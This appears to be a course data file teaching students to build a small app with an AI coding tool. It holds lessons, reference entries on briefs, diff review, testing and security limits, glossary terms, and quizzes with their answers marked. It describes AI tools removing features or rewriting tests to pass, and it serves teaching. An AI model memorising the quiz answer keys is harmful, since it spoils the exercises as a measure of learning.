              ["6", "Sorting, “Due back today”", "Changed test put back, `isOverdue` fixed"],
              ["7", "Offline, icons", "Nothing to fix; asked about `clone()`"],
              ["8", "Two fixes that didn’t work", "Found the cause and described the fix"]
            ]},
          "Read the right column from top to bottom. Two rounds needed nothing. In the others, someone had to notice a problem and decide what to do. If you found some of them yourself, that person was you.",
          "Nothing in this column needed fast typing. What it needed was to know what `innerHTML` does, what UTC is, and what the brief says."
        ]},
        {h:"The same job in two styles", body:[
          "The hand-built app from Unit 12 and the AI version pass the same feature tests. A backup from one opens in the other. But they aren’t twins. Both of these functions are about the order of the list:",
          {code:"function overdueFirst(list, today) {\n  const late = list.filter((tool) => isOverdue(tool, today));\n  const others = list.filter((tool) => !isOverdue(tool, today));\n  return late.concat(others);\n}", lang:"js", label:"Built by hand"},
          {code:"function sortTools(tools) {\n  const sortKey = (tool) => (tool.borrower === \"\" ? \"none\" : tool.due);\n  return [...tools].sort((a, b) => sortKey(a).localeCompare(sortKey(b)));\n}", lang:"js", label:"AI version"},
          {table:[
              ["", "By hand", "AI version"],
              ["What it does", "Overdue tools first. The others keep their order", "Earliest due date first. Tools on the shelf last"],
              ["How it reads", "Three steps with names", "Shorter and denser: a `?`, two `(…) =>` and `localeCompare`"],
              ["Why it differs", "The first brief asked for it", "The request in Round 6 asked for sorting by date"]
            ]},
          "`condition ? a : b` is a short `if`: it gives `a` when the condition is true, and `b` when it isn’t. `[...tools]` makes a copy, so the saved list keeps its own order. `localeCompare` says which of two texts comes first. Neither version is wrong. The question is which one **you** can change next month."
        ]},
        {h:"Your turn 1: the next morning", body:[
          {h:"Your turn 1"},
          "Imagine both apps open on a phone. It is the evening of December 24, and the ladder is due today. You go to sleep. On the morning of December 25, you pick up the phone and look at each app.",
          "The hand-built version has this line near its end:",
          {code:"document.addEventListener(\"visibilitychange\", openSavedList);", lang:"js", label:"Only in the hand-built version"},
          "`visibilitychange` happens when you leave a page or come back to it. `openSavedList` reads the list again and draws it with today’s date.",
          "The AI version has no line like this. What does each app show? Whose mistake is it?"
        ]},
        {h:"Check Your turn 1", body:[
          {table:[
              ["App", "What you see on December 25"],
              ["By hand", "“Overdue: Aoi has it. It was due Dec 24, 2026.”"],
              ["AI version", "“Aoi has it. Due back today.” It is yesterday’s sentence, until the list is drawn again"]
            ]},
          "Is the tool to blame? The brief says that a tool is overdue from the day after. But it doesn’t say anything about an app that stays open. Nobody asked for it, and **nobody checked**. The feature list has no line for it either.",
          "So this is the gap that Lesson 2 promised. The hand-built version has the line because Unit 12, Lesson 9 tests an app that stays open.",
          {ex:"When I come back to the app after a break, it shows the right day.\nExample: the app is open on December 24. I look again on December 25, without reloading. The ladder is overdue.", label:"Example: a line for the brief", mono:true},
          "The best source for a brief is still a person with the app in their hand."
        ]},
        {h:"Was it faster?", body:[
          "“It wrote the code in a minute” is true, and it isn’t an answer. Count the whole path:",
          {fig:"<svg viewBox=\"0 0 340 262\"><text x=\"10\" y=\"22\">By hand</text><rect class=\"d-rose\" x=\"10\" y=\"32\" width=\"60\" height=\"38\" rx=\"6\" stroke-width=\"2\"/><text class=\"s\" x=\"40\" y=\"55\" text-anchor=\"middle\">Plan</text><rect class=\"d-lup\" x=\"74\" y=\"32\" width=\"150\" height=\"38\" rx=\"6\" stroke-width=\"2\"/><text class=\"s\" x=\"149\" y=\"55\" text-anchor=\"middle\">Write</text><rect class=\"d-sage\" x=\"228\" y=\"32\" width=\"100\" height=\"38\" rx=\"6\" stroke-width=\"2\"/><text class=\"s\" x=\"278\" y=\"55\" text-anchor=\"middle\">Test and repair</text><text x=\"10\" y=\"112\">With an AI tool</text><rect class=\"d-rose\" x=\"10\" y=\"122\" width=\"80\" height=\"38\" rx=\"6\" stroke-width=\"2\"/><text class=\"s\" x=\"50\" y=\"145\" text-anchor=\"middle\">Brief</text><rect class=\"d-gold\" x=\"94\" y=\"122\" width=\"22\" height=\"38\" rx=\"6\" stroke-width=\"2\"/><rect class=\"d-lup\" x=\"120\" y=\"122\" width=\"90\" height=\"38\" rx=\"6\" stroke-width=\"2\"/><text class=\"s\" x=\"165\" y=\"145\" text-anchor=\"middle\">Read</text><rect class=\"d-sage\" x=\"214\" y=\"122\" width=\"114\" height=\"38\" rx=\"6\" stroke-width=\"2\"/><text class=\"s\" x=\"271\" y=\"145\" text-anchor=\"middle\">Test and repair</text><path class=\"d-ink\" d=\"M105 162 V186\" stroke-width=\"2\"/><text class=\"s\" x=\"105\" y=\"202\" text-anchor=\"middle\">The tool writes</text><text class=\"s\" x=\"170\" y=\"232\" text-anchor=\"middle\">The widths are only an example.</text><text class=\"s\" x=\"170\" y=\"249\" text-anchor=\"middle\">Your own log gives you the real ones.</text></svg>", alt:"Two bars. By hand: plan, write, test and repair, where writing is the longest part. With an AI tool: brief, a very short part where the tool writes, then read, then test and repair. The widths are only an example.", cap:"The writing gets short. The parts around it don’t disappear."},
          {list:[
              "**Start** the clock when you begin the brief or the plan.",
              "**Stop** it when the version has passed your whole feature list.",
              "**Include** every repair, every circle, and every line you had to look up.",
              "**Remember** the order. The second time you build an app, you know it better. So the second version has an advantage, whichever way you make it."
            ]}
        ]},
        {h:"What do you understand?", body:[
          "Take the finished code and mark each function with one of three signs:",
          {table:[
              ["Sign", "Meaning", "What to do"],
              ["✓✓", "I could write this again without help", "Nothing"],
              ["✓", "I can explain it, but I couldn’t write it yet", "Practice it once by hand"],
              ["?", "I can’t explain it", "Learn it, or replace it with something you know, before others use the app"]
            ]},
          "Be strict. “I have seen this before” isn’t “I can explain this”. A good test is to say it aloud, to a person or a rubber duck, without looking at any notes."
        ]},
        {h:"Your turn 2: explain three lines", body:[
          {h:"Your turn 2"},
          "These lines are from the AI version. Explain each one in one or two sentences, and give each one a sign.",
          {code:"const taken = tools.some((tool) => tool.name.toLowerCase() === name.toLowerCase());", lang:"js", label:"Line 1, from nameProblem"},
          {code:"return Array.isArray(tools) && tools.every(isTool) ? tools : null;", lang:"js", label:"Line 2, from readBackup"},
          {code:"const [file] = $(\"#import\").files;", lang:"js", label:"Line 3, from importBackup"}
        ]},
        {h:"Check Your turn 2", body:[
          {list:[
              "**Line 1:** `some` asks whether at least one tool passes the test. The test compares the two names in small letters. So `taken` is `true` if the name is already in the list, also with other capitals.",
              "**Line 2:** is it a list, and is **every** item a real tool? Then give back the list. If not, give back `null`, which means “not a backup” here.",
              "**Line 3:** the file field has a list of chosen files. `[file]` takes the first one and names it `file`. If nobody chose a file, `file` is `undefined`."
            ]},
          "How many question marks did you have? One isn’t a problem. It is the next thing to learn, with a real example in front of you."
        ]},
        {h:"Say how it was made", body:[
          "If other people use your app, tell them. A short note in the README is enough.",
          {ex:"## How this was made\nI wrote the brief, chose the steps and tested every version.\nAn AI coding tool wrote most of the code. I read all of it.\nI can explain every function. The service worker is the newest part for me,\nso look there first if something breaks.\nYour list stays in your browser. The app sends nothing to anyone.\nFound a mistake? Please open an issue.", label:"Example: a README note", mono:true},
          "It doesn’t boast, and it doesn’t apologize. The sentence about the service worker is the bravest one. It tells the next reader where to look.",
          "At work or in a course, follow the rules there first ({{ai-at-work-disclosure}})."
        ]},
        {h:"Which way, next time?", body:[
          {table:[
              ["Your situation", "A good way"],
              ["You want to learn a new idea", "By hand first. Ask a tool for explanations, not for code"],
              ["You know the idea, and it is routine", "Let the tool write, and read it"],
              ["You need it once, for yourself, with no private data", "The tool, with a quick look. That is what vibe coding was meant for"],
              ["Other people will depend on it", "Whichever way you like, with all four checks"],
              ["Accounts, payments, health data", "An expert (Lesson 6)"]
            ]},
          "You have now done both. You built something from an empty file, and you directed, read, tested and refused code that wasn’t yours. The two skills need each other. The first one tells you what good code looks like. The second one lets you use it."
        ]},
        {h:"Where you’ll see this", body:[
          {list:[
              "**With a calculator:** it is faster, and it helps most when you can feel that a result is wrong.",
              "**With translation tools:** the person who knows both languages gets the most out of them.",
              "**In job interviews:** “Did you use AI?” is an easy question if you have a log and can explain your code."
            ]}
        ]},
        {h:"Common mistakes", body:[
          {table:[
              ["Mistake", "Better"],
              ["Comparing only how the two apps look", "Compare what they do, also the next morning"],
              ["Counting only the minutes in which code appears", "Count until all checks have passed"],
              ["“I understand it”, after nodding at the screen", "Explain it aloud, without notes"],
              ["Hiding that a tool helped", "Two honest sentences in the README"]
            ]}
        ]},
        {h:"Key terms", body:[
          {terms:["app-ai-vibe-coding", "app-ai-brief-term", "app-ai-last-good", "readme"]}
        ]}
      ],
      try:[
        {id:"t2u13-l8-x1", after:0, type:"mcq", q:"Which reading of the quiz study is fair?", options:[
            {t:"AI assistants stop people from learning anything new at all", why:"That’s too strong. The AI group still got about half of the answers right."},
            {t:"The study proves that everyone learns best without any help", why:"The study compared two groups in one task, so it can’t prove anything about everyone."},
            {t:"The AI group learned less on average, and how they used it mattered", ok:true, why:"This reading says what the study found, and it also stays within the limits of the study."},
            {t:"The result can be ignored, because a company did the research", why:"You can be more careful with a company’s own research, but that’s no reason to ignore it."}
          ]},
        {id:"t2u13-l8-x2", after:5, type:"sort", q:"You compare the time it took to build an app by hand and with an AI tool. Does this count toward the AI version’s time?", buckets:["Count it", "Don’t count it"], items:[
            {t:"Writing the brief", b:0, why:"The AI version needs a brief, so the time for writing it counts."},
            {t:"Looking up what `clone()` does", b:0, why:"You had to look this up before you could keep the line, so it’s part of the work."},
            {t:"Two failed fixes, and going back", b:0, why:"Going in circles takes real time too, so include it."},
            {t:"Choosing a tool to try, because you were curious", b:1, why:"You were curious about tools in general, so this time doesn’t belong to one version of the app."},
            {t:"Going through the feature list", b:0, why:"The version isn’t finished until you’ve gone through the list, so this time counts."},
            {t:"Lunch", b:1, why:"You don’t work on the app during lunch, so stop the clock."}
          ]},
        {id:"t2u13-l8-x3", after:6, type:"match", q:"How well do you know your code? Match each sentence with the right mark.", pairs:[
            ["“I can write this loop on paper right now.”", "✓✓ I could write it again", "If you can write the loop again without help, you’ve reached the strongest level."],
            ["“I can tell you what it does, but I’d need help to write it.”", "✓ I can explain it", "Being able to explain the code is enough to keep it. Practice writing it once."],
            ["“It has something to do with caches, I think.”", "? I can’t explain it", "“I think” shows that you’re not sure. Look it up before others use the app."]
          ]},
        {id:"t2u13-l8-x4", after:9, type:"spot", q:"This is a README note. Tap the sentences that aren’t honest or don’t help.", ask:"is a problem", parts:[
            {t:"An AI tool wrote the first version of the search.", flag:false, why:"Readers learn which part the tool wrote."},
            " ",
            {t:"I tested it with 12 cases, and they are in tests.js.", flag:false, why:"Readers can open tests.js and check the 12 cases themselves."},
            " ",
            {t:"The code is completely free of mistakes.", flag:true, why:"No test can show that code has no mistakes at all."},
            " ",
            {t:"The service worker is the part I know least well.", flag:false, why:"The writer admits what they don’t know well, and that helps the next reader."},
            " ",
            {t:"The AI is responsible for any problems.", flag:true, why:"A tool can’t be responsible. The person who publishes the app is."}
          ]},
        {id:"t2u13-l8-x5", after:4, type:"mcq", q:"What is the best lesson from the app that stayed open overnight?", options:[
            {t:"Tools can’t handle dates, so write date code by hand", why:"There was no mistake in the date code. The brief didn’t mention this case."},
            {t:"The AI version is worse, because code by hand has no gaps", why:"Code written by hand has gaps too. Someone found this one by watching a person use the app."},
            {t:"Apps should be closed every evening to stay correct", why:"People won’t remember to close it every evening, so the app should expect to stay open."},
            {t:"Add the case to the brief, to the tests and to the feature list", ok:true, why:"If the case is in all three places, you’ll check every later version for it."}
          ]},
        {id:"t2u13-l8-x6", after:5, type:"number", q:"You built an app with an AI tool. Your log says: brief 40 minutes, tool writes 5, reading 35, testing and repairs 60. How many minutes did it take?", answer:140, tol:0, unit:"minutes", why:"40 + 5 + 35 + 60 = 140. The tool was writing for only 5 of these minutes.", wrongs:[
            {v:5, tol:0, why:"You counted only the time in which the tool was writing."},
            {v:100, tol:0, why:"You left out the 40 minutes for the brief. Without it, there would be no app."},
            {v:45, tol:0, why:"You counted only the brief and the writing. Add the reading, the testing and the repairs."}
          ]},
        {id:"t2u13-l8-x7", after:10, type:"explain", q:"You will build one more small app. Would you write it by hand, or direct an AI tool? Give your reasons.", size:"4–6 sentences", model:"I would like to make a study timer. I have never written a timer, and I want to learn how it works. So I would write the counting part by hand and ask a tool only for explanations. The page around it is routine for me now, so a tool could write that. I would read it all and go through my feature list before anyone else uses it.", points:[
            "Names the goal: learning, speed or people who depend on it",
            "Gives a reason that fits the goal",
            "Says how the result will be checked",
            "May mix both ways"
          ]}
      ],
      apply:{intro:"Finish the unit with an honest look at your own work.", tasks:[
          {t:"Compare, explain, and tell people", how:[
              "**Two versions:** put your Unit 12 app and your new version side by side. Use the same test plan on both. **One version:** compare the two styles above with the way you would write it.",
              "Add up the time from your log for each version, from the plan to the last check.",
              "Go through the code of the version you will keep. Mark each function ✓✓, ✓ or ?.",
              "Take one “?” and learn it, or replace it with code you know. Run the feature list again.",
              "Write the note “How this was made” for your README. If it is ready, publish the app as in Unit 12, Lesson 10.",
              "Show the app to one person, and tell them how it was made."
            ], write:"Faster: … because… Better in version A: … Better in version B: … I can’t explain yet: … How this was made: …"}
        ], proof:"A comparison in your own words, a marked list of functions with one “?” fewer than before, and an honest note in the README."},
      read:[
        {book:"missing", where:"“Agentic Coding”", note:"Read it once more, from the beginning. You will recognize much of it now."},
        {book:"ejs", where:"Chapter 2, “Program Structure”", note:"For anyone who wants to turn a “?” into a “✓”. Then go on to the chapter you need."}
      ],
      sources:[
        {t:"Shen, J. H. and Tamkin, A. (January 2026), “How AI Impacts Skill Formation”, arXiv preprint 2601.20245 (the authors work for Anthropic, which makes AI assistants)", url:"https://arxiv.org/abs/2601.20245v1"},
        {t:"METR (July 2025), Measuring the Impact of Early-2025 AI on Experienced Open-Source Developer Productivity", url:"https://metr.org/blog/2025-07-10-early-2025-ai-experienced-os-dev-study/"},
        {t:"MDN Web Docs, Document: visibilitychange event", url:"https://developer.mozilla.org/en-US/docs/Web/API/Document/visibilitychange_event"}
      ]
    }
  ],
  codex:[
    {id:"app-ai-brief", title:"A brief for an AI coding tool", aka:["project brief", "brief.md", "spec for an AI tool"], tags:["ai", "code", "planning"], summary:"One page that says what an app does, for whom, and what it must never do. The tool works from it, and you check against it.", levels:{starter:[
          "When you ask an AI tool for an app in one sentence, it has to guess the rest. A **brief** is one page that answers the important questions first.",
          "Think of a note for a house sitter. “Look after the flat” isn’t enough. You write which plants need water, where the key is, and that the cat must never go out.",
          {ol:[
              "**Who is it for?** One person, one problem, one device.",
              "**What does it do?** A short list of features.",
              "**How is it built?** Languages and files.",
              "**What must it never do?** The rules that protect people.",
              "**What does everyone need?** Labels, keyboard, small screens.",
              "**How do we work?** One step at a time, and a list of changes."
            ]},
          "End with one example that has exact values. Then you can test it: “Due December 24. On December 25, it is overdue.”",
          "Give the brief to the tool at the start. Then keep it open, because you will use it in every check."
        ], builder:[
          "A good line in a brief can be tested. Compare:",
          {table:[
              ["Vague", "Testable"],
              ["Easy to use", "Every field has a label, and Tab reaches every button"],
              ["Works on phones", "Fits a 360-pixel screen without scrolling sideways"],
              ["Safe", "Never sends anything to another address"],
              ["Good messages", "Says what happened and what to do next"]
            ]},
          {h:"The never list"},
          "This part is short. Finish the sentence “I would be ashamed if the app…”. For most small apps, three lines are a good start:",
          {list:["Never send anything to another address.", "Never treat typed text as HTML.", "Never delete or replace data without asking."]},
          {h:"How we work"},
          "Add the rules of the work itself: one step at a time, change only what the step needs, list every changed file and everything removed, never change a test to make it pass, ask when something is unclear.",
          {h:"Keep it alive"},
          "Save the brief as `brief.md` with the code. When you find a gap, add a line, and give the tool the new version. When a rule changes, change the brief first, then the test, then the code.",
          "Use only sample names and data in it. The brief goes to the tool’s company, and perhaps into a public repository."
        ], pro:[
          "A brief guides a language model. It doesn’t force it. A rule can be missed, above all in a long text or late in a long conversation. So each rule needs a check that doesn’t depend on the tool: a test, a search in the code, or a look at the network.",
          {h:"Where the brief is kept"},
          "Many coding agents read a file with standing instructions at the start of each session. The name of the file depends on the tool. Such a file is a good place for “How we work”. Keep it short, because every line takes part of the space that the model can use.",
          {h:"How exact should it be?"},
          {list:[
              "Decide early what is expensive to change later: the shape of the data, the storage key, the languages, the limits.",
              "Leave open what you can judge by looking: spacing, words on a button.",
              "Give examples for rules with limits: the day itself, zero, one, the longest name."
            ]},
          {h:"What a brief can’t replace"},
          "It holds what you know today. Watching one real person use the app will show needs that no brief contained, such as an app that stays open overnight. Add them, with an example.",
          "In larger teams, the same idea has other names: requirements, specification, acceptance criteria. The last one is closest to the testable lines here: the conditions under which the work counts as done."
        ]}, related:["app-ai-change-review", "ai-coding-tools", "clear-ai-requests", "design-brief-guide"], sources:[{t:"MIT, The Missing Semester (2026), “Agentic Coding”", url:"https://missing.csail.mit.edu/2026/agentic-coding"}], checked:"2026-12"},
    {id:"app-ai-change-review", title:"Reading an AI change: what to look at first", aka:["reviewing a diff", "review order", "accept or refuse"], tags:["ai", "code", "review", "git"], summary:"A reading order for changes written by an AI tool: files, removed lines, tests, extras, and then the new part.", levels:{starter:[
          "After each step, an AI tool sends a message and a change. The **message** says what it did. The **change** shows it. Read the change.",
          "It is like getting your car back from a garage. The bill says “small service”. You still look at what was replaced.",
          "Read in this order:",
          {ol:[
              "**Files:** is there one you didn’t expect?",
              "**Removed lines:** did the app lose something?",
              "**Tests:** were old ones changed?",
              "**Extras:** is there something you didn’t ask for?",
              "**The new part:** can you say what each line does?"
            ]},
          "Then choose: **keep** it, **ask** about it, or **refuse** it. You can refuse one part and keep the rest.",
          "If you can’t explain a line, you aren’t ready to keep it."
        ], builder:[
          "In Git, `git status` gives you the list of files, and `git diff` the changed lines. Look before you use `git add`. New files don’t appear in `git diff`, so open them yourself.",
          {table:[
              ["What you see", "What it may mean"],
              ["A file that has nothing to do with the step", "An extra change, or a misunderstanding"],
              ["A removed button, label or function", "A lost feature, perhaps under the name “tidied”"],
              ["A different expected answer in an old test", "The code broke a rule, and the test was changed to fit"],
              ["A new `http` address or `<script src=`", "Data may leave, or outside code may come in"],
              ["An empty `catch`", "Failures are hidden"]
            ]},
          {h:"Words to notice in the message"},
          "“Tidied”, “cleaned up”, “improved”, “small reliability improvement”, “updated the tests to match”. They may be harmless. Each of them names a change that you didn’t ask for.",
          {h:"A clear refusal"},
          "Say what you saw, which line of the brief it breaks, and what to do instead. For example: “You changed the test for the due day. My brief says that a tool is overdue from the day after. Put the old test back, and fix the code.”",
          "After the fix, compare again with the last good version. The difference should contain only what you wanted."
        ], pro:[
          "Tests, linters and reviews find different things. In the sample session written for Unit 13, a removed button caused no error and no failed test, because its function was removed as well and the tests covered only the rules file. Only the diff and a manual feature list could show it.",
          {h:"Changed tests"},
          "A new test beside the old ones adds a check. A changed expected answer changes what counts as right. Review test files first, and run the **old** tests with the **new** code. If one fails, the brief decides which side is right.",
          {h:"Size"},
          "Google’s public guide for reviewers and authors asks for small changes, because they are reviewed faster and more thoroughly. With AI tools, writing is so quick that the reading becomes the slow part. So limit the size of a step by what you can read, not by what the tool can write.",
          {h:"A second tool as reviewer"},
          "Another AI tool can point to problems that you missed. Use it as one more hint. It has no responsibility for the result, and it may miss the same things as the first tool.",
          {h:"Commits"},
          "Commit only checked versions, one step each. Then `git diff` always compares with something you trust, and a bad step can be undone by itself."
        ]}, related:["ai-code-review", "git-diff", "app-ai-brief", "app-ai-stranger-test"], sources:[
        {t:"Google Engineering Practices, “Small CLs”", url:"https://google.github.io/eng-practices/review/developer/small-cls.html"},
        {t:"MIT, The Missing Semester (2026), “Agentic Coding”", url:"https://missing.csail.mit.edu/2026/agentic-coding"}
      ], checked:"2026-12"},
    {id:"app-ai-stranger-test", title:"Testing a small app like a stranger", aka:["feature list", "regression check by hand", "test plan"], tags:["ai", "code", "testing"], summary:"How to test an app with the input, places and habits that its builder forgets, and how to check that old features still work.", levels:{starter:[
          "The builder of an app knows where to tap. A stranger doesn’t. So play a stranger for a few minutes.",
          {list:[
              "**In a hurry:** tap twice, leave a field empty.",
              "**Precise:** type a very long name, or one with a tag in it, such as `<b>Hat</b>`.",
              "**Far away:** use another time zone or alphabet.",
              "**Late:** open the app after midnight.",
              "**Careless:** reload, or open the wrong file.",
              "**Without a mouse:** use only the keyboard.",
              "**Offline:** switch the network off."
            ]},
          "Write down what **should** happen before you try. Then compare.",
          "Keep a list of all features that work: add, lend, return, reload and so on. After every change, go through the whole list. A new feature can break an old one, and you won’t notice if you test only the new part."
        ], builder:[
          "A test plan needs three columns: *I do this*, *it should*, *it did*. Fill in the second one from your brief.",
          {h:"Limits"},
          "Many mistakes happen at the limits of a rule. For a due date, test the day before, the day itself and the day after. For a list, test zero items, one item and many.",
          {h:"Dates"},
          "In JavaScript, `new Date(\"2026-12-24\")` is read as midnight in UTC. West of UTC, that is still December 23. For days on a calendar, build the date from its parts, or compare the texts:",
          {code:"function toLocalDate(due) {\n  const [year, month, day] = due.split(\"-\").map(Number);\n  return new Date(year, month - 1, day);\n}", lang:"js", label:"A day in the person’s own time zone"},
          {h:"Can the test fail?"},
          "Break the code for a moment and run the tests. If nothing fails, no test covers that line. Then change it back.",
          {h:"Report"},
          "A useful report has the action, the result, the expected result and the place: “My time zone is UTC−5. I chose December 24, and the list shows Dec 23.”"
        ], pro:[
          "Automatic tests and a manual list find different things. Unit tests check rules quickly and exactly, but they see only the functions they call. A manual list covers the page, the storage and how the app feels, but it is slow, and people skip it. For a small app, use both.",
          {h:"Testing other places and times"},
          "In Chrome’s developer tools, the **Sensors** panel can set another location with its time zone. Testing tools such as Playwright can set the time zone and the clock in code. For the example app of Unit 13, five time zones and three times of day were tested: shortly after midnight, noon, and shortly before midnight.",
          {h:"Time zone facts"},
          {list:[
              "Offsets run from UTC−12 to UTC+14, so two places can have different dates at any moment.",
              "A date without a time, as in `2026-12-24`, is read as UTC. The same text with a time and no zone is read as local time.",
              "For a calendar day, don’t store a moment in time. Store the text `YYYY-MM-DD`."
            ]},
          {h:"Long sessions"},
          "An app that stays open keeps the date it had when the page was last drawn. The `visibilitychange` event lets it refresh when the person comes back.",
          "No amount of testing shows that there are no mistakes. It shows that the cases you tried work. Choose cases that hurt most if they fail."
        ]}, related:["testing-basics", "debugging-strategies", "app-ai-change-review", "site-accessibility-check"], sources:[{t:"MDN Web Docs, Date.parse()", url:"https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Date/parse"}], checked:"2026-12"},
    {id:"app-ai-when-stuck", title:"When an AI coding tool goes in circles", aka:["AI is stuck", "fresh start", "doom loop"], tags:["ai", "code", "debugging"], summary:"How to notice that a tool repeats a failed idea, and how to get out: go back, find the cause, ask for one change.", levels:{starter:[
          "Sometimes an AI tool repairs the same problem again and again, and it stays broken. Each answer says “Fixed!”. You are in a circle.",
          "It is like looking for your keys in the same pocket for the fourth time. You need another idea, not more tries.",
          {ol:[
              "**Stop** after two failed fixes with the same idea.",
              "**Go back** to the last version that worked.",
              "**Find the cause.** Look at a real value. Make the problem small.",
              "**Ask for one exact change**, or make it yourself.",
              "**Test** it, and save the good version."
            ]},
          "“It’s still broken” gives the tool nothing new. A cause does: “The button is removed when the list is built again, so it can’t get the focus.”"
        ], builder:[
          {h:"Signs"},
          {list:[
              "The new fix is the old one with a small extra, such as a wait.",
              "Your messages get shorter, and the answers stay sure.",
              "Repairing one thing brings an old mistake back.",
              "The code grows, and the problem stays."
            ]},
          {h:"Find the cause"},
          "Use the normal debugging steps. Print a value just before the line that fails. Take parts away until the problem is small. Write a sentence that starts “It fails because…”. You can ask the tool for possible causes and a test for each one, and tell it not to change any code.",
          {h:"Start a new conversation"},
          "The old chat still contains the wrong ideas. In a new one, give the brief, the good version of the files, the exact problem and what you have ruled out.",
          {h:"Or put the tool away"},
          "If you know the line, change it by hand. If nobody can find the cause, ask a person. If the feature isn’t worth the evening, leave it out."
        ], pro:[
          "A chat model gets the earlier conversation as part of its input. Wrong guesses in it can shape the later answers. A study by researchers from Microsoft and Salesforce compared tasks given in one message with the same tasks given in pieces. Across 15 models, results were 39% lower on average with the pieces. The conversations were simulated, and newer models may do better or worse.",
          {h:"What follows from this"},
          {list:[
              "Collect what you know, and put it in one complete request.",
              "Keep the state of the project outside the chat: brief, commits, tests, log.",
              "When you rule out an idea, write it down. Then neither you nor the tool will try it again."
            ]},
          {h:"Agents that run tests"},
          "An agent that can run tests may leave a circle by itself, because it gets real results. It may also find the wrong way out and change the test. Read the diff of the tests first.",
          {h:"Two tries: a rule of thumb"},
          "Two failed fixes with different ideas are normal debugging. Two with the same idea are a sign. The number isn’t scientific. It is a point at which to stop and think, chosen before you are tired."
        ]}, related:["debugging-strategies", "app-ai-change-review", "app-ai-brief", "dom-basics"], sources:[
        {t:"Laban, P. and others (2025), “LLMs Get Lost In Multi-Turn Conversation”, ICLR 2026", url:"https://arxiv.org/abs/2505.06120v1"},
        {t:"MIT, The Missing Semester (2026), “Agentic Coding”", url:"https://missing.csail.mit.edu/2026/agentic-coding"}
      ], checked:"2026-12"},
    {id:"app-ai-ask-expert", title:"When a small app needs an expert", aka:["what not to build alone", "limits of a beginner’s app", "security expert"], tags:["ai", "privacy", "security", "code"], summary:"Accounts, payments, health data, children’s data and shared databases need more than a working screen. How to notice it, and whom to ask.", levels:{starter:[
          "Some apps are safe to build at home. A packing list on your own phone can’t hurt anyone. Others need someone with special knowledge, even if an AI tool can make them in an hour.",
          "A shelf is a good weekend project. For the electricity in the wall, you call an electrician.",
          "Get an expert when your app has:",
          {list:[
              "accounts and passwords",
              "payments",
              "health data, or data about children",
              "one database for many people",
              "decisions about people, such as who gets a place"
            ]},
          "Often there is a smaller version that you can build. A page with the times of a class needs no accounts. A link to a ticket service needs no payment code.",
          "Ask yourself: if this goes wrong, who gets hurt, and did they agree to the risk?"
        ], builder:[
          {table:[
              ["Your app has…", "A safer way for you", "Whom to ask"],
              ["Payments", "A link to a payment company’s own page", "The company’s support, and a developer"],
              ["Sign-up for an event", "A form from a known service", "The person responsible for data at the organization"],
              ["Accounts", "Leave them out: save on the device", "A web developer with security experience"],
              ["Health or children’s data", "Keep it out of the app", "The privacy officer, or your country’s data-protection authority"]
            ]},
          {h:"Check what leaves the device"},
          {ol:[
              "Search the code for `http`, `fetch`, `<script src=` and `<link`.",
              "Open the Network panel, and use every feature.",
              "Write down each address with its reason. If there’s no reason, remove the address."
            ]},
          {h:"Keys"},
          "Everything that a page loads can be read by its visitors. A secret key in page code is a published key. Take it out, cancel it, and make a new one. A feature that needs a secret needs a server.",
          "Use sample data when you ask an AI tool for help. Real backups contain real people."
        ], pro:[
          "A missing access rule is invisible from the front. In February 2026, researchers at Wiz published a report about Moltbook, a social network for AI agents. A key in the site’s code let anyone read and change its database. They counted about 1.5 million exposed tokens. The founder had said that AI tools wrote the code. The site worked normally all the time.",
          {h:"Public keys and access rules"},
          "Some database services are made to be used directly from a browser. Their page key is public on purpose. The protection comes from rules in the database that say who may read or write each row. Without them, the public key opens everything. If you can’t write and test such rules, don’t use this design for other people’s data.",
          {h:"What an expert adds"},
          {list:[
              "a list of who could attack, and what they could win",
              "tests from the side of an attacker, not only of a user",
              "knowledge of the laws that apply where the users are",
              "a plan for the day something goes wrong"
            ]},
          {h:"AI as a security reviewer"},
          "An AI review can find known patterns, such as a key in the code. It can also miss a hole or report one that doesn’t exist. If you can’t judge the answer, it doesn’t lower the risk for the people in your database.",
          "Laws differ from country to country. This entry is general information, not legal advice."
        ]}, related:["gitignore-secrets", "what-not-to-paste", "ai-decisions-about-people", "site-privacy-legal"], sources:[
        {t:"Wiz (February 2026), “Hacking Moltbook”", url:"https://wiz.io/blog/exposed-moltbook-database-reveals-millions-of-api-keys"},
        {t:"OWASP, Secrets Management Cheat Sheet", url:"https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html"}
      ], checked:"2026-12"}
  ],
  terms:[
    {id:"app-ai-vibe-coding", term:"Vibe coding", def:"Letting an AI tool write code and going by the result, without reading the code. The name is from February 2025."},
    {id:"app-ai-brief-term", term:"Brief for an AI tool", def:"One page that says who an app is for, what it does, how it is built and what it must never do. The tool works from it, and you check against it.", codex:"app-ai-brief"},
    {id:"app-ai-never-list", term:"Never list", def:"The part of a brief with things the app must never do, because they would harm people or break a promise.", codex:"app-ai-brief"},
    {id:"app-ai-last-good", term:"Last good version", def:"The last saved version that passed all your checks. You go back to it when a step fails.", codex:"app-ai-when-stuck"},
    {id:"app-ai-changed-test", term:"Changed test", def:"An old test whose expected answer is different after a change. It needs a reason in the brief. Without one, it may hide a mistake.", codex:"app-ai-change-review"},
    {id:"app-ai-regression-check", term:"Regression check", def:"Going through everything that worked before, to make sure that a change hasn’t broken it. A simple feature list is enough for a small app.", codex:"app-ai-stranger-test"},
    {id:"app-ai-hidden-request", term:"Hidden request", def:"Contact with another address that an app makes without telling the person who uses it. You find it in the code or in the browser’s Network panel.", codex:"app-ai-ask-expert"},
    {id:"app-ai-circle", term:"Going in circles", def:"When an AI tool offers new versions of an idea that has already failed, and the cause stays the same.", codex:"app-ai-when-stuck"},
    {id:"app-ai-fresh-start", term:"Fresh start", def:"A new conversation with only the brief, the last good files, the exact problem and what you know about it. The old wrong ideas stay behind.", codex:"app-ai-when-stuck"}
  ],
  bank:[
    {id:"t2u13-q01", lesson:"t2u13-l1", level:1, q:"What does “vibe coding” mean, as its inventor first described it?", options:[
        {t:"Writing code by hand while an AI tool explains each line", why:"This would be learning with a tutor. In vibe coding, the person hardly looks at the code."},
        {t:"Letting an AI tool write the code, and not reading it", ok:true, why:"In vibe coding, you go by how the result looks and feels. The inventor suggested it for small weekend projects."},
        {t:"Planning the look and mood of an app before any code exists", why:"Planning the look is part of design. “Vibe coding” is about how the code gets written."},
        {t:"Using an AI tool to find mistakes in code that you wrote", why:"In this case, a tool reviews your code. In vibe coding, the tool writes the code."}
      ]},
